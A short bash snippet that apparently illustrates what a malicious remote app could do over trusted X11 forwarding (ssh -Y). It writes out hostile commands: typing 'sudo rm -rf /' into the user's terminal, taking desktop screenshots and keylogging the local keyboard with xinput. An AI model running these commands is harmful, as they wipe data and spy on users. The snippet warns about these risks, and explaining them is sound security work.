#!/usr/bin/env bash
# With -Y (trusted), a malicious app on the remote could:
xdotool key --window $(xdotool getactivewindow) "super+l"  # Lock your screen
xdotool type "sudo rm -rf /"  # Type into your terminal
import -window root screenshot.png  # Screenshot your desktop
xinput test <keyboard-id>  # Keylog your local keyboard
